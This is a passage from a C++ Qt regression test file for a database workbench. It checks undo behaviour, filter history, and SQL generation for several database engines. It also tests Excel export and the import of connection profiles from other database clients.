        QVERIFY(schemaActions.contains(quesail::NodeAction::RunDatabaseSqlFile));

        const auto tablesActions = quesail::nodeActions(
            QStringLiteral("tables"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(tablesActions.contains(quesail::NodeAction::ImportTable));

        const auto tableActions = quesail::nodeActions(
            QStringLiteral("table"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(tableActions.contains(quesail::NodeAction::ImportTable));

        quesail::CatalogNode sysSchema;
        sysSchema.kind = QStringLiteral("schema");
        sysSchema.schema = QStringLiteral("SYS_CATALOG");
        const auto sysActions = quesail::scopedNodeActions(
            sysSchema, true, quesail::DatabaseKind::Oscar);
        QVERIFY(!sysActions.contains(quesail::NodeAction::ImportTable));
    }
}

void WorkbenchRegressionTest::testSprintSFeatures() {
    // S1 (#16438): Cell-level and multi-cell undo for uncommitted DataGridModel edits
    {
        DataGridModel model;
        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id");
        c1.primaryKey = 1;
        c2.name = QStringLiteral("name");
        c3.name = QStringLiteral("note");
        model.schema.columns = {c1, c2, c3};
        model.editable = true;

        quesail::DataRowChange row1;
        row1.original = row1.values = {1, QStringLiteral("Alice"), QStringLiteral("v1")};
        quesail::DataRowChange row2;
        row2.original = row2.values = {2, QStringLiteral("Bob"), QStringLiteral("v2")};
        model.rows = {row1, row2};

        QVERIFY(!model.isCellModified(model.index(0, 1)));
        QVERIFY(model.setData(model.index(0, 1), QStringLiteral("Alice_Edited")));
        QVERIFY(model.setData(model.index(0, 2), QStringLiteral("v1_edited")));
        QVERIFY(model.setData(model.index(1, 2), QStringLiteral("v2_edited")));
        QVERIFY(model.isCellModified(model.index(0, 1)));
        QVERIFY(model.isCellModified(model.index(0, 2)));
        QCOMPARE(model.pendingCount(), 2);

        // Reverting one cell keeps sibling modified cell in the same row intact
        model.restoreCell(model.index(0, 1));
        QCOMPARE(model.data(model.index(0, 1), Qt::EditRole).toString(), QStringLiteral("Alice"));
        QVERIFY(!model.isCellModified(model.index(0, 1)));
        QVERIFY(model.isCellModified(model.index(0, 2)));
        QCOMPARE(model.rows.at(0).state, quesail::DataRowState::Modified);

        // Batch revert remaining modified cells across rows
        const int reverted = model.restoreCells({model.index(0, 1), model.index(0, 2), model.index(1, 2)});
        QCOMPARE(reverted, 2);
        QCOMPARE(model.rows.at(0).state, quesail::DataRowState::Clean);
        QCOMPARE(model.rows.at(1).state, quesail::DataRowState::Clean);
        QCOMPARE(model.pendingCount(), 0);
    }

    // S2 (#15694): Persistent DataPane filter history (MRU, dedup, clear)
    {
        const QString key = QStringLiteral("test-sprint-s-filter-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] { DataPane::clearFilterHistory(key); });

        QVERIFY(DataPane::loadFilterHistory(key).isEmpty());
        DataPane::recordFilterHistory(key, {QStringLiteral("status"), quesail::DataFilter::Equal, QStringLiteral("active")});
        DataPane::recordFilterHistory(key, {QStringLiteral("email"), quesail::DataFilter::Contains, QStringLiteral("@example.com")});
        DataPane::recordFilterHistory(key, {QStringLiteral("status"), quesail::DataFilter::Equal, QStringLiteral("active")});
        DataPane::recordFilterHistory(key, {QString{}, quesail::DataFilter::Equal, QStringLiteral("ignored")});

        const auto loaded = DataPane::loadFilterHistory(key);
        QCOMPARE(loaded.size(), 2);
        QCOMPARE(loaded.at(0).column, QStringLiteral("status"));
        QCOMPARE(loaded.at(0).value, QStringLiteral("active"));
        QCOMPARE(loaded.at(1).column, QStringLiteral("email"));

        DataPane::clearFilterHistory(key);
        QVERIFY(DataPane::loadFilterHistory(key).isEmpty());
    }

    // S3 (#14726): Schema Compare unchecks destructive OnlyInTarget objects by default
    {
        QVERIFY(SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::OnlyInSource));
        QVERIFY(SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::Modified));
        QVERIFY(!SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::OnlyInTarget));
        QVERIFY(!SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::Identical));
    }

    // S4 (#16579): MySQL / TDSQL / OceanBase MySQL partition metadata SQL & TablePane tab visibility
    {
        const QString sql = quesail::mysqlPartitionMetadataSql(QStringLiteral("'sales'"), QStringLiteral("'orders'"));
        QVERIFY(sql.contains(QStringLiteral("information_schema.PARTITIONS")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_METHOD")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_DESCRIPTION")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_NAME IS NOT NULL")));

        quesail::ConnectionProfile tdsqlProfile;
        tdsqlProfile.id = QStringLiteral("tdsql-1");
        tdsqlProfile.driver = quesail::DatabaseKind::TdSql;
        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.database = QStringLiteral("sales");
        node.object = QStringLiteral("orders");
        TablePane pane(tdsqlProfile, node, true);
        auto *partPage = pane.findChild<QWidget *>(QStringLiteral("tablePartitionsPage"));
        auto *sections = pane.findChild<QTabWidget *>(QStringLiteral("tableDesignSections"));
        QVERIFY(partPage);
        QVERIFY(sections);

        quesail::TableDefinition def;
        def.node = node;
        def.exists = true;
        def.detailsLoaded = true;
        def.columns = {quesail::TableColumn{QStringLiteral("id"), QStringLiteral("id"), QStringLiteral("bigint")}};
        def.partitions = {
            {QStringLiteral("p0"), QStringLiteral("HASH"), QStringLiteral("NONE"), QString{}, QString{}, 500, 1},
            {QStringLiteral("p1"), QStringLiteral("HASH"), QStringLiteral("NONE"), QString{}, QString{}, 510, 2}
        };
        pane.acceptDefinition(def);
        QVERIFY(sections->isTabVisible(sections->indexOf(partPage)));
    }

    // S5 (#6752): Nacos configuration rename mutation & plan generation
    {
        QVERIFY(quesail::isNacosMutation(QStringLiteral("renameConfig")));
        quesail::ConnectionProfile nacos;
        nacos.driver = quesail::DatabaseKind::Nacos;
        nacos.database = QStringLiteral("public");

        const auto req = quesail::nacosRequest(nacos, QJsonObject{
            {QStringLiteral("operation"), QStringLiteral("renameConfig")},
            {QStringLiteral("namespaceId"), QStringLiteral("dev")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("old.yaml")},
            {QStringLiteral("newDataId"), QStringLiteral("new.yaml")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        });
        QCOMPARE(req.operation, QStringLiteral("renameConfig"));
        QCOMPARE(req.targetGroup, QStringLiteral("DEFAULT_GROUP"));
        QCOMPARE(req.targetDataId, QStringLiteral("new.yaml"));
        QVERIFY(req.writes);

        QVERIFY_THROWS_EXCEPTION(std::exception, quesail::nacosRequest(nacos, QJsonObject{
            {QStringLiteral("operation"), QStringLiteral("renameConfig")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("same.yaml")},
            {QStringLiteral("newDataId"), QStringLiteral("same.yaml")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        }));

        const auto plan = quesail::buildNacosRenamePlan(QJsonObject{
            {QStringLiteral("namespaceId"), QStringLiteral("dev")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("old.yaml")},
            {QStringLiteral("content"), QStringLiteral("key: value\n")},
            {QStringLiteral("type"), QStringLiteral("yaml")},
            {QStringLiteral("desc"), QStringLiteral("service cfg")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        }, QStringLiteral("APP_GROUP"), QStringLiteral("new.yaml"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("operation")).toString(), QStringLiteral("createConfig"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("groupName")).toString(), QStringLiteral("APP_GROUP"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("dataId")).toString(), QStringLiteral("new.yaml"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("content")).toString(), QStringLiteral("key: value\n"));
        QCOMPARE(plan.deleteCommand.value(QStringLiteral("operation")).toString(), QStringLiteral("deleteConfig"));
        QCOMPARE(plan.deleteCommand.value(QStringLiteral("confirm")).toString(), QStringLiteral("old.yaml"));
    }

    // S6 (#16183): Multi-table batch Excel workbook export with unique sanitized sheet names
    {
        QSet<QString> used;
        const QString s1 = quesail::sanitizeXlsxSheetName(QStringLiteral("orders/2026:main"), used);
        const QString s2 = quesail::sanitizeXlsxSheetName(QStringLiteral("orders/2026:main"), used);
        const QString sLong = quesail::sanitizeXlsxSheetName(QString(40, QLatin1Char('A')), used);
        QCOMPARE(s1, QStringLiteral("orders_2026_main"));
        QCOMPARE(s2, QStringLiteral("orders_2026_main_2"));
        QVERIFY(sLong.size() <= 31);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString outPath = dir.filePath(QStringLiteral("batch_tables.xlsx"));
        quesail::QueryResult usersRes;
        usersRes.columns = {QStringLiteral("id"), QStringLiteral("name")};
        usersRes.rows = {{1, QStringLiteral("Alice")}};
        quesail::QueryResult ordersRes;
        ordersRes.columns = {QStringLiteral("order_id"), QStringLiteral("amount")};
        ordersRes.rows = {{1001, 88}};

        quesail::exportMultiTableXlsxFile(
            outPath,
            {
                {QStringLiteral("users"), usersRes, {}},
                {QStringLiteral("orders"), ordersRes, {}}
            },
            quesail::TaskContext{quesail::cancellation(), {}});

        const QStringList sheets = quesail::readXlsxSheetNames(outPath);
        QCOMPARE(sheets, (QStringList{QStringLiteral("users"), QStringLiteral("orders")}));
        const auto p1 = quesail::readXlsxPreview(outPath, 1);
        QCOMPARE(p1.columns, (QStringList{QStringLiteral("order_id"), QStringLiteral("amount")}));
        QCOMPARE(p1.rows.size(), 1);
        QCOMPARE(p1.rows.at(0).at(0).toString(), QStringLiteral("1001"));
    }
}

void WorkbenchRegressionTest::testSprintSBugFixesAndRegressions() {
    // S7 (#16298): Oracle 10g compatibility avoids ALL_ARGUMENTS.DEFAULTED when includeDefaulted=false
    {
        const QString sql11 = quesail::oracleRoutineMetadataSql(QStringLiteral("'HR'"), false, true);
        const QString sql10 = quesail::oracleRoutineMetadataSql(QStringLiteral("'HR'"), false, false);
        QVERIFY(sql11.contains(QStringLiteral("a.defaulted")));
        QVERIFY(!sql10.contains(QStringLiteral("defaulted"), Qt::CaseInsensitive));

        const QString pSql11 = quesail::oracleParameterMetadataSql(QStringLiteral("'HR'"), false, true, true);
        const QString pSql10 = quesail::oracleParameterMetadataSql(QStringLiteral("'HR'"), false, true, false);
        QVERIFY(pSql11.contains(QStringLiteral("a.defaulted")));
        QVERIFY(!pSql10.contains(QStringLiteral("defaulted"), Qt::CaseInsensitive));

        const QString cat11 = quesail::oracleCatalogParametersSql(QStringLiteral("'HR'"), QStringLiteral("'CALC'"), true);
        const QString cat10 = quesail::oracleCatalogParametersSql(QStringLiteral("'HR'"), QStringLiteral("'CALC'"), false);
        QVERIFY(cat11.contains(QStringLiteral("defaulted")));
        QVERIFY(!cat10.contains(QStringLiteral("defaulted")));
    }

    // S8 (#15829): MariaDB DEFAULT NULL never emitted as DEFAULT 'NULL' on comment edits or schema compare
    {
        QString reason;
        QCOMPARE(quesail::normalizeMariaDbColumnDefault(QStringLiteral("NULL"), false, reason),
                 QStringLiteral("NULL"));
        QCOMPARE(quesail::normalizeMariaDbColumnDefault(QStringLiteral("'NULL'"), false, reason),
                 QStringLiteral("'NULL'"));
        QVERIFY(reason.isEmpty());

        quesail::ConnectionProfile maria;
        maria.driver = quesail::DatabaseKind::MariaDB;
        quesail::TableDefinition before, after;
        before.exists = after.exists = true;
        before.node.kind = after.node.kind = QStringLiteral("table");
        before.node.database = after.node.database = QStringLiteral("app");
        before.node.object = after.node.object = QStringLiteral("t1");
        quesail::TableColumn col;
        col.originalName = col.name = QStringLiteral("note");
        col.type = QStringLiteral("varchar(100)");
        col.nullable = true;
        col.defaultExpression = QStringLiteral("NULL");
        before.columns = {col};
        col.comment = QStringLiteral("备注更新");
        after.columns = {col};

        const QStringList stmts = quesail::tableChangeSql(maria, before, after);
        const QString combined = stmts.join(QLatin1Char('\n'));
        QVERIFY(!combined.contains(QStringLiteral("DEFAULT 'NULL'")));
        QVERIFY(combined.contains(QStringLiteral("DEFAULT NULL")));

        quesail::TableColumn emptyNullable = col;
        emptyNullable.defaultExpression.clear();
        emptyNullable.comment.clear();
        col.comment.clear();
        quesail::er::Project srcProj, dstProj;
        srcProj.driver = dstProj.driver = quesail::DatabaseKind::MariaDB;
        srcProj.database = dstProj.database = QStringLiteral("app");
        before.columns = {col};
        after.columns = {emptyNullable};
        srcProj.add(before, true);
        dstProj.add(after, true);
        const auto diff = quesail::compareSchemaProjects(srcProj, dstProj);
        QCOMPARE(diff.modifiedCount, 0);
        QCOMPARE(diff.identicalCount, 1);
    }

    // S9 (#16510): MySQL ERROR 1820 / 1862 expired password detection & password change SQL
    {
        QVERIFY(quesail::isMySqlExpiredPasswordError(1820, QStringLiteral("You must reset your password using ALTER USER statement")));
        QVERIFY(quesail::isMySqlExpiredPasswordError(1862, QStringLiteral("Your password has expired")));
        QVERIFY(quesail::isMySqlExpiredPasswordError(0, QStringLiteral("ERROR 1820 (HY000): must reset your password")));
        QVERIFY(!quesail::isMySqlExpiredPasswordError(1045, QStringLiteral("Access denied for user")));

        QCOMPARE(quesail::mysqlChangeExpiredPasswordSql(QStringLiteral("New'Pass\\1")),
                 QStringLiteral("ALTER USER USER() IDENTIFIED BY 'New''Pass\\\\1'"));
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::mysqlChangeExpiredPasswordSql(QString{}));
    }

    // S10 (#15934): Oracle routine INVALID compile status badge detail
    {
        QCOMPARE(quesail::formatOracleObjectStatusDetail(QStringLiteral("PROCEDURE"), QStringLiteral("INVALID")),
                 QStringLiteral("INVALID · PROCEDURE"));
        QCOMPARE(quesail::formatOracleObjectStatusDetail(QStringLiteral("FUNCTION"), QStringLiteral("VALID")),
                 QStringLiteral("FUNCTION"));
        QCOMPARE(quesail::formatOracleObjectStatusDetail({}, QStringLiteral("invalid")),
                 QStringLiteral("INVALID"));
    }

    // S11 (#16230): SQL Server routine/view save line-ending normalization
    {
        const QString mixed = QStringLiteral("CREATE PROC dbo.p1\nAS\r\nBEGIN\r  SELECT 1;\nEND\n");
        const QString normalized = quesail::normalizeSqlServerSourceLineEndings(mixed);
        QCOMPARE(normalized, QStringLiteral("CREATE PROC dbo.p1\r\nAS\r\nBEGIN\r\n  SELECT 1;\r\nEND\r\n"));
        QVERIFY(quesail::sqlSourceEquivalentIgnoringLineEndings(
            QStringLiteral("CREATE VIEW dbo.v1 AS\nSELECT 1;"),
            QStringLiteral("CREATE VIEW dbo.v1 AS\r\nSELECT 1;")));
    }

    // S12 (#16696): PostgreSQL logical SQL dump covers sequences and full schema objects
    {
        const QString seqDdl = quesail::buildPostgresSequenceDdl(
            QStringLiteral("public"), QStringLiteral("order_seq"), 100, 2, 1, 99999, 10, true);
        QCOMPARE(seqDdl,
                 QStringLiteral("CREATE SEQUENCE IF NOT EXISTS \"public\".\"order_seq\" "
                                "INCREMENT BY 2 MINVALUE 1 MAXVALUE 99999 START WITH 100 CACHE 10 CYCLE;"));

        quesail::CatalogNode schemaNode;
        schemaNode.kind = QStringLiteral("schema");
        schemaNode.database = QStringLiteral("appdb");
        schemaNode.schema = QStringLiteral("public");
        const QStringList args = quesail::pgwireDumpArguments(quesail::DatabaseKind::PostgreSQL, schemaNode, false);
        QVERIFY(args.contains(QStringLiteral("--schema")));
        QVERIFY(args.contains(QStringLiteral("--schema-only")));
        QVERIFY(!args.contains(QStringLiteral("--table")));
    }
}

void WorkbenchRegressionTest::testSprintTFeatures() {
    // T1 (#12465): Schema Compare deploy script supports continueOnError
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile target;
        target.driver = quesail::DatabaseKind::SQLite;
        target.database = dir.filePath(QStringLiteral("schema_sync_continue.db"));
        {
            QFile initFile(target.database);
            QVERIFY(initFile.open(QIODevice::WriteOnly));
        }

        const QStringList statements{
            QStringLiteral("CREATE TABLE t_ok_1 (id INTEGER PRIMARY KEY)"),
            QStringLiteral("CREATE TABLE bad syntax ???"),
            QStringLiteral("CREATE TABLE t_ok_2 (name TEXT)")
        };

        const auto stopRes = quesail::applySchemaSyncSql(target, statements, quesail::cancellation(), false);
        QVERIFY(!stopRes.error.isEmpty());
        QCOMPARE(stopRes.failedStatements, 0);

        target.database = dir.filePath(QStringLiteral("schema_sync_continue_2.db"));
        {
            QFile initFile2(target.database);
            QVERIFY(initFile2.open(QIODevice::WriteOnly));
        }
        const auto contRes = quesail::applySchemaSyncSql(target, statements, quesail::cancellation(), true);
        QCOMPARE(contRes.appliedStatements, 2);
        QCOMPARE(contRes.failedStatements, 1);
        QCOMPARE(contRes.statementErrors.size(), 1);
        QCOMPARE(contRes.statementErrors.first().index, 1);

        auto db = quesail::connectDatabase(target);
        const auto tables = db->execute(
            QStringLiteral("SELECT name FROM sqlite_master WHERE type='table' ORDER BY name"),
            {}, quesail::cancellation());
        QVERIFY(tables.error.isEmpty());
        QCOMPARE(tables.rows.size(), 2);
        QCOMPARE(tables.rows.at(0).value(0).toString(), QStringLiteral("t_ok_1"));
        QCOMPARE(tables.rows.at(1).value(0).toString(), QStringLiteral("t_ok_2"));
    }

    // T2 (#16087 + #14811): Filtered column select-all/invert + SQL copy excludes hidden columns
    {
        QTreeWidget tree;
        tree.setColumnCount(1);
        auto *a = new QTreeWidgetItem(&tree, {QStringLiteral("user_id")});
        a->setCheckState(0, Qt::Checked);
        a->setHidden(false);
        auto *b = new QTreeWidgetItem(&tree, {QStringLiteral("user_name")});
        b->setCheckState(0, Qt::Unchecked);
        b->setHidden(false);
        auto *hiddenItem = new QTreeWidgetItem(&tree, {QStringLiteral("secret_hash")});
        hiddenItem->setCheckState(0, Qt::Checked);
        hiddenItem->setHidden(true);

        quesail::ui::invertFilteredColumnItems(tree);
        QCOMPARE(a->checkState(0), Qt::Unchecked);
        QCOMPARE(b->checkState(0), Qt::Checked);
        QCOMPARE(hiddenItem->checkState(0), Qt::Checked);

        quesail::ui::selectFilteredColumnItems(tree, true);
        QCOMPARE(a->checkState(0), Qt::Checked);
        QCOMPARE(b->checkState(0), Qt::Checked);
        QCOMPARE(hiddenItem->checkState(0), Qt::Checked);

        ResultModel model;
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("hidden_col"), QStringLiteral("name")};
        res.columnTypes = {QStringLiteral("INT"), QStringLiteral("VARCHAR"), QStringLiteral("VARCHAR")};
        res.rows = {{1, QStringLiteral("skip"), QStringLiteral("Alice")}};
        model.setResult(res);

        quesail::ui::ObjectGrid grid;
        grid.setModel(&model);
        grid.setProperty("quesailTableName", QStringLiteral("users"));
        grid.setColumnHidden(1, true);
        grid.selectAll();
        const QString sql = quesail::ui::resultSelectionSqlInsert(&grid);
        QVERIFY(sql.contains(QStringLiteral("id")));
        QVERIFY(sql.contains(QStringLiteral("name")));
        QVERIFY(!sql.contains(QStringLiteral("hidden_col")));
        QVERIFY(!sql.contains(QStringLiteral("skip")));
    }

    // T3 (#15340 + #16254): Completion activation delay + SQL editor line spacing persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.completionTriggerDelayMs = 500;
        saved.editorLineSpacing = 1.45;
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QCOMPARE(loaded.completionTriggerDelayMs, 500);
        QVERIFY(std::abs(loaded.editorLineSpacing - 1.45) < 1e-6);

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("SELECT 1;\nSELECT 2;"));
        editor.applyPreferences(12, 4, false, true, 1, loaded.completionTriggerDelayMs, loaded.editorLineSpacing);
        QCOMPARE(editor.completionTriggerDelayMs(), 500);
        QVERIFY(std::abs(editor.lineSpacingFactor() - 1.45) < 1e-6);
        const QTextBlockFormat fmt = editor.document()->firstBlock().blockFormat();
        QCOMPARE(fmt.lineHeightType(), QTextBlockFormat::ProportionalHeight);
        QCOMPARE(qRound(fmt.lineHeight()), 145);

        editor.setCompletionTriggerDelayMs(9999);
        QCOMPARE(editor.completionTriggerDelayMs(), 2000);
    }

    // T4 (#16142 + #15109): Object & schema filter wildcards (* / ?) and inverse exclusion (!)
    {
        QVERIFY(NavigationPane::matchesObjectFilterPattern(QStringLiteral("app_orders"), QStringLiteral("app_*")));
        QVERIFY(!NavigationPane::matchesObjectFilterPattern(QStringLiteral("my_app_orders"), QStringLiteral("app_*")));
        QVERIFY(NavigationPane::matchesObjectFilterPattern(QStringLiteral("t_1"), QStringLiteral("t_?")));
        QVERIFY(!NavigationPane::matchesObjectFilterPattern(QStringLiteral("t_12"), QStringLiteral("t_?")));
        QVERIFY(NavigationPane::matchesObjectFilterPattern(QStringLiteral("public"), QStringLiteral("!tmp_*, !pg_*")));
        QVERIFY(!NavigationPane::matchesObjectFilterPattern(QStringLiteral("pg_catalog"), QStringLiteral("!tmp_*, !pg_*")));
        QVERIFY(NavigationPane::matchesObjectFilterPattern(QStringLiteral("orders"), QStringLiteral("ord*, !ord_bak*")));
        QVERIFY(!NavigationPane::matchesObjectFilterPattern(QStringLiteral("ord_bak_2025"), QStringLiteral("ord*, !ord_bak*")));
    }

    // T5 (#12448 + #13848): Copy column comment role + DataPane total pages formatting
    {
        ResultModel model;
        quesail::QueryResult res;
        res.columns = {QStringLiteral("status")};
        res.rows = {{QStringLiteral("ok")}};
        model.setResult(res);
        model.setColumnComments({QStringLiteral("订单状态码")});
        QCOMPARE(quesail::ui::columnCommentAt(model, 0), QStringLiteral("订单状态码"));

        DataGridModel gridModel;
        quesail::DataPageResult page;
        quesail::TableColumn col;
        col.name = QStringLiteral("amount");
        col.comment = QStringLiteral("结算金额");
        page.schema.columns = {col};
        gridModel.setPage(page);
        QCOMPARE(quesail::ui::columnCommentAt(gridModel, 0), QStringLiteral("结算金额"));

        QCOMPARE(DataPane::formatPageProgressLabel(2, 100, 350), QStringLiteral("第 2 / 4 页"));
        QCOMPARE(DataPane::formatPageProgressLabel(3, 100, -1), QStringLiteral("第 3 页"));
    }

    // T6 (#16319): Dameng & Oracle batch invalid object compilation SQL
    {
        const QString dmQuery = quesail::invalidObjectsQuerySql(quesail::DatabaseKind::Dameng, QStringLiteral("APP_USER"));
        QVERIFY(dmQuery.contains(QStringLiteral("ALL_OBJECTS"), Qt::CaseInsensitive));
        QVERIFY(dmQuery.contains(QStringLiteral("STATUS <> 'VALID'"), Qt::CaseInsensitive));
        QVERIFY(dmQuery.contains(QStringLiteral("OWNER = 'APP_USER'"), Qt::CaseInsensitive));

        QCOMPARE(quesail::buildCompileObjectSql(quesail::DatabaseKind::Dameng,
                     {QStringLiteral("APP"), QStringLiteral("V_ORDER"), QStringLiteral("VIEW"), QStringLiteral("INVALID")}),
                 QStringLiteral("ALTER VIEW \"APP\".\"V_ORDER\" COMPILE"));
        QCOMPARE(quesail::buildCompileObjectSql(quesail::DatabaseKind::Oracle,
                     {QStringLiteral("HR"), QStringLiteral("PKG_UTIL"), QStringLiteral("PACKAGE BODY"), QStringLiteral("INVALID")}),
                 QStringLiteral("ALTER PACKAGE \"HR\".\"PKG_UTIL\" COMPILE BODY"));
    }
}

void WorkbenchRegressionTest::testSprintTBugFixesAndRegressions() {
    // T7 (#16255): MySQL / GoldenDB BIT(n) exports as 0/1 rather than TRUE/FALSE
    {
        QVERIFY(quesail::isBitColumnType(QStringLiteral("BIT(1)")));
        QVERIFY(quesail::isBitColumnType(QStringLiteral("bit")));
        QVERIFY(!quesail::isBitColumnType(QStringLiteral("VARCHAR(10)")));

        QCOMPARE(quesail::formatBitCellValue(QByteArray::fromHex("01"), QStringLiteral("BIT(1)")), QStringLiteral("1"));
        QCOMPARE(quesail::formatBitCellValue(QByteArray::fromHex("00"), QStringLiteral("BIT(1)")), QStringLiteral("0"));
        QCOMPARE(quesail::formatBitCellValue(QVariant(true), QStringLiteral("BIT(1)")), QStringLiteral("1"));
        QCOMPARE(quesail::formatBitCellValue(QVariant(false), QStringLiteral("BIT(1)")), QStringLiteral("0"));

        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("isDeleted")};
        res.columnTypes = {QStringLiteral("INT"), QStringLiteral("BIT(1)")};
        res.rows = {{1, QVariant(true)}, {2, QVariant(false)}};

        const QString csv = QString::fromUtf8(
            quesail::exportResult(res, quesail::ResultExportFormat::Csv, quesail::DatabaseKind::GoldenDb));
        QVERIFY(!csv.contains(QStringLiteral("TRUE"), Qt::CaseInsensitive));
        QVERIFY(!csv.contains(QStringLiteral("FALSE"), Qt::CaseInsensitive));
        QVERIFY(csv.contains(QStringLiteral("\"1\"")));
        QVERIFY(csv.contains(QStringLiteral("\"0\"")));

        const QString json = QString::fromUtf8(
            quesail::exportResult(res, quesail::ResultExportFormat::Json, quesail::DatabaseKind::GoldenDb));
        QVERIFY(!json.contains(QStringLiteral("true")));
        QVERIFY(json.contains(QStringLiteral("[1,1]")));
        QVERIFY(json.contains(QStringLiteral("[2,0]")));
    }

    // T8 (#16263 + #13460): DBeaver XuguDB recognition + Another Redis Desktop Manager JSON import
    {
        const QByteArray dbeaverJson = R"({
            "connections": {
                "xugu-1": {
                    "provider": "generic",
                    "driver": "com.xugu.cloudjdbc.Driver",
                    "name": "Prod XuguDB",
                    "configuration": {
                        "host": "10.0.0.25",
                        "port": "5138",
                        "database": "SYSTEM",
                        "user": "SYSDBA",
                        "url": "jdbc:xugu://10.0.0.25:5138/SYSTEM"
                    }
                }
            }
        })";
        const auto dbeaverPlan = quesail::parseThirdPartyConnections(
            dbeaverJson, QStringLiteral("data-sources.json"), {});
        QCOMPARE(dbeaverPlan.detectedFormat, quesail::ThirdPartyClientKind::DBeaver);
        QCOMPARE(dbeaverPlan.items.size(), 1);
        QCOMPARE(dbeaverPlan.items.first().profile.driver, quesail::DatabaseKind::XuguDb);
        QCOMPARE(dbeaverPlan.items.first().profile.port, 5138);

        const QByteArray ardmJson = R"([
            {
                "connectionName": "Prod Redis Cluster",
                "host": "redis.internal",
                "port": 6380,
                "auth": "secret-pass",
                "db": 2,
                "cluster": true,
                "sslOptions": {"ca": "/tmp/ca.pem"},
                "sshOptions": {"host": "bastion.internal", "port": 2222, "username": "ops", "password": "ssh-secret"}
            }
        ])";
        const auto ardmPlan = quesail::parseThirdPartyConnections(
            ardmJson, QStringLiteral("connections.json"), {});
        QCOMPARE(ardmPlan.detectedFormat, quesail::ThirdPartyClientKind::AnotherRedisDesktop);
        QCOMPARE(ardmPlan.items.size(), 1);
        const auto &p = ardmPlan.items.first().profile;
        QCOMPARE(p.driver, quesail::DatabaseKind::Redis);
        QCOMPARE(p.host, QStringLiteral("redis.internal"));
        QCOMPARE(p.port, 6380);
        QCOMPARE(p.database, QStringLiteral("2"));
        QCOMPARE(p.redis.mode, quesail::RedisMode::Cluster);
        QVERIFY(p.tls);
        QVERIFY(p.ssh.enabled);
        QVERIFY(p.password.isEmpty());
        QVERIFY(ardmPlan.items.first().warning.contains(QStringLiteral("密码")));
    }

    // T9 (#15128): KingbaseES V8R6 schema objects SQL avoids boolean/text UNION mismatch
    {
        const QString sqlWithPkg = quesail::kingbaseSchemaObjectsSql(QStringLiteral("'public'"), true);
        const QString sqlNoPkg = quesail::kingbaseSchemaObjectsSql(QStringLiteral("'public'"), false);
        QVERIFY(sqlWithPkg.contains(QStringLiteral("::text")));
        QVERIFY(sqlWithPkg.contains(QStringLiteral("concat(")));
        QVERIFY(sqlWithPkg.contains(QStringLiteral("sys_package")));
        QVERIFY(!sqlNoPkg.contains(QStringLiteral("sys_package")));
    }

    // T10 (#15206): ClickHouse & keyless table single-row delete safety predicate
    {
        quesail::TableDefinition chSchema;
        chSchema.node.kind = QStringLiteral("table");
        chSchema.node.database = QStringLiteral("analytics");
        chSchema.node.object = QStringLiteral("events");
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("event_id");
        c1.type = QStringLiteral("UInt64");
        c2.name = QStringLiteral("payload");
        c2.type = QStringLiteral("String");
        chSchema.columns = {c1, c2};

        quesail::DataRowChange rowChange;
        rowChange.state = quesail::DataRowState::Deleted;
        rowChange.original = {42, QStringLiteral("click")};

        const auto truncBlocked = quesail::validateRowDeleteSafety(
            quesail::DatabaseKind::ClickHouse, chSchema, rowChange, true);
        QVERIFY(!truncBlocked.allowed);

        const QString chDeleteSql = quesail::buildSafeRowDeleteSql(
            quesail::DatabaseKind::ClickHouse, chSchema, rowChange, false);
        QCOMPARE(chDeleteSql,
                 QStringLiteral("ALTER TABLE `analytics`.`events` DELETE WHERE `event_id` = 42 AND `payload` = 'click'"));
    }

    // T11 (#14698 + #14109): Spacebar does not accept completion; CTE column list omits table prefix
    {
        QVERIFY(!SqlEditor::shouldAcceptCompletionOnKey(Qt::Key_Space, Qt::NoModifier, true));
        QVERIFY(SqlEditor::shouldAcceptCompletionOnKey(Qt::Key_Tab, Qt::NoModifier, true));
        QVERIFY(SqlEditor::shouldAcceptCompletionOnKey(Qt::Key_Return, Qt::NoModifier, true));
